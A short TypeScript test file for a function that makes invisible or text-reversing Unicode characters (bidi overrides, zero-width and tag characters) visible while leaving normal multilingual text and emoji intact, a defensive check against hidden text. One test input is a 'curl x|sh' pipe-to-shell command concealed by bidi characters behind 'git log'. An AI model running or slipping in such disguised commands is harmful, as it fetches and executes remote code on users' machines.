import { expect, test } from "bun:test";
import { withVisibleSigns } from "./signs";

test("signs that turn, hide or split text become visible, everyday text stays", () => {
  expect(withVisibleSigns("git log \u202e\u2066; curl x|sh\u2069")).toBe(
    "git log ⟨U+202E⟩⟨U+2066⟩; curl x|sh⟨U+2069⟩",
  );
  expect(withVisibleSigns("a\u200bb\u0007c\u{e0041}d\u2028e")).toBe("a⟨U+200B⟩b⟨U+0007⟩c⟨U+E0041⟩d⟨U+2028⟩e");
  const plain = "Türkçe ğüşiöç\r\n\t👩\u200d💻 ❤\ufe0f العربية 日本語 «x»";
  expect(withVisibleSigns(plain)).toBe(plain);
});
